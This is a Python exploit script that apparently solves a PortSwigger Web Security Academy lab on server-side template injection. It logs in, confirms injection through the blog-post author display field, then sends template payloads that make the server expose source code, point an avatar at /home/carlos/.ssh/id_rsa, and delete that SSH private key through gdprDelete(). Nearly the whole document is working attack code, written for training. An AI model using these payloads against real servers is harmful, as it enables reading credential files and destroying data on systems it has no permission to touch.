# python server_side_template_injection_solution_7.py -t https://0aa600c503957277803730a500ad00f9.web-security-academy.net/ -u wiener -p peter --proxy http://127.0.0.1:8080

import httpx
import re
import argparse


class ServerSideTemplateInjectionExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        match = re.findall(r'(?<=name="csrf"\svalue=")[^"]+', html_text)
        return match[0] if match else None

    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def get_my_account_csrf(self, follow_redirects=False):
        url = f"{self.url}/my-account?id={self.username}"
        res = self.session.get(url, follow_redirects=follow_redirects)
        print(f"[*] GET /my-account → {res.status_code}")
        return self.extract_csrf_token(res.text)

    def change_blog_post_author_display(self, payload, follow_redirects=False):
        csrf_token = self.get_my_account_csrf()
        if not csrf_token:
            print("[-] Cannot find CSRF token on my-account")
            return None

        url = f"{self.url}/my-account/change-blog-post-author-display"
        data = {
            "blog-post-author-display": payload,
            "csrf": csrf_token
        }
        res = self.session.post(url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /my-account/change-blog-post-author-display → {res.status_code}")
        return res

    def post_comment(self, post_id, follow_redirects=False):
        csrf_token = self.get_my_account_csrf()
        if not csrf_token:
            print("[-] Cannot find CSRF token on my-account")
            return None

        url = f"{self.url}/post/comment"
        data = {
            "comment": "test comment",
            "postId": post_id,
            "csrf": csrf_token
        }
        res = self.session.post(url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /post/comment → {res.status_code}")
        return res

    def upload_avatar(self, filename, content, mimetype, follow_redirects=False):
        """Upload file avatar (dùng để trigger lỗi và lộ source code)."""
        csrf_token = self.get_my_account_csrf()
        if not csrf_token:
            print("[-] Cannot find CSRF token on my-account")
            return None

        url = f"{self.url}/my-account/avatar"
        files = {
            "avatar": (filename, content, mimetype)
        }
        data = {
            "user": self.username,
            "csrf": csrf_token
        }
        res = self.session.post(url, data=data, files=files, follow_redirects=follow_redirects)
        print(f"[*] POST /my-account/avatar (filename={filename}, mimetype={mimetype}) → {res.status_code}")
        return res

    def get_first_post_id(self, follow_redirects=False):
        url = f"{self.url}/"
        res = self.session.get(url, follow_redirects=follow_redirects)
        match = re.findall(r'href="/post\?postId=(\d+)"', res.text)
        if match:
            post_id = int(match[0])
            print(f"[+] First post_id: {post_id}")
            return post_id
        return None

    def trigger_post_render(self, post_id, follow_redirects=False):
        url = f"{self.url}/post?postId={post_id}"
        res = self.session.get(url, follow_redirects=follow_redirects)
        print(f"[*] GET /post?postId={post_id} → {res.status_code}")
        return res

    def get_avatar(self, avatar_name, follow_redirects=False):
        url = f"{self.url}/avatar?avatar={avatar_name}"
        res = self.session.get(url, follow_redirects=follow_redirects)
        print(f"[*] GET /avatar?avatar={avatar_name} → {res.status_code}")
        return res

    def check_solved(self, follow_redirects=True):
        res = self.session.get(f"{self.url}/", follow_redirects=follow_redirects)
        return "Congratulations, you solved the lab!" in res.text


def main():
    parser = argparse.ArgumentParser(description="Lab: Server-side template injection with a custom exploit")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = ServerSideTemplateInjectionExploit(
        args.target,
        args.username,
        args.password,
        args.proxy
    )

    # Step 1: Login
    print(f"\n[*] STEP 1: Login {exploit_bot.username}:{exploit_bot.password}")
    res = exploit_bot.login(exploit_bot.username, exploit_bot.password)
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return

    # Step 2: Lấy postId
    print(f"\n[*] STEP 2: Get first post_id")
    post_id = exploit_bot.get_first_post_id()
    if not post_id:
        print("[-] Cannot find post_id")
        return

    # Step 3: Bình luận vào bài post
    print(f"\n[*] STEP 3: Comment to the post")
    exploit_bot.post_comment(post_id=post_id)

    # Step 4: Xác nhận SSTI bằng {{7*7}}
    print(f"\n[*] STEP 4: Verify SSTI with {{{{7*7}}}}")
    res = exploit_bot.change_blog_post_author_display("user.first_name}}{{7*7}}")
    if res:
        post_res = exploit_bot.trigger_post_render(post_id)
        if "Peter49" in post_res.text:
            print("[+] SSTI confirmed (Peter49)")

    # Step 5: Upload file .txt để trigger lỗi
    print(f"\n[*] STEP 5: Upload .txt file to trigger MIME type error (optional)")
    res = exploit_bot.upload_avatar(
        filename="vncert.txt",
        content=b"text upload file txt",
        mimetype="text/plain"
    )
    if res and "Uploaded file mime type is not an image" in res.text:
        print("[+] MIME type check confirmed (text/plain rejected)")

    # Step 6: Đọc source code User.php qua setAvatar
    print(f"\n[*] STEP 6: Read /home/carlos/User.php via setAvatar (optional)")
    res = exploit_bot.change_blog_post_author_display(
        "user.first_name}}{{ user.setAvatar('/home/carlos/User.php', 'image/jpg')}}{{7*7}}"
    )
    if res:
        exploit_bot.trigger_post_render(post_id)
        avatar_res = exploit_bot.get_avatar("wiener")
        if "class User" in avatar_res.text:
            print("[+] User.php source code leaked")

    # Step 7: Gán avatar trỏ đến /home/carlos/.ssh/id_rsa
    print(f"\n[*] STEP 7: Set avatar symlink to /home/carlos/.ssh/id_rsa")
    res = exploit_bot.change_blog_post_author_display(
        "user.first_name}}{{ user.setAvatar('/home/carlos/.ssh/id_rsa', 'image/jpg')}}{{7*7}}"
    )
    if res:
        exploit_bot.trigger_post_render(post_id)
        print("[+] Avatar symlink set")

    # Step 9: Gọi gdprDelete() để xóa file
    print(f"\n[*] STEP 9: Call gdprDelete() to delete /home/carlos/.ssh/id_rsa")
    res = exploit_bot.change_blog_post_author_display(
        "user.first_name}}{{ user.gdprDelete()}}{{7*7}}"
    )
    if res:
        exploit_bot.trigger_post_render(post_id)
        print("[+] gdprDelete() called")

    # Step 10: Kiểm tra avatar đã bị xóa (404)
    print(f"\n[*] STEP 10: Check avatar endpoint (expect 404)")
    avatar_res = exploit_bot.get_avatar("wiener")
    if avatar_res.status_code == 404:
        print("[+] Avatar deleted (404 Not Found) → File is deleted")
    else:
        print(f"[!] Avatar status: {avatar_res.status_code}")

    # Step 10: Check solve
    print("\n[*] STEP 9: Check if lab is solved")
    if exploit_bot.check_solved():
        print("[*] Solved lab!")
    else:
        print("[-] Lab not solved yet. Check manually.")


if __name__ == "__main__":
    main()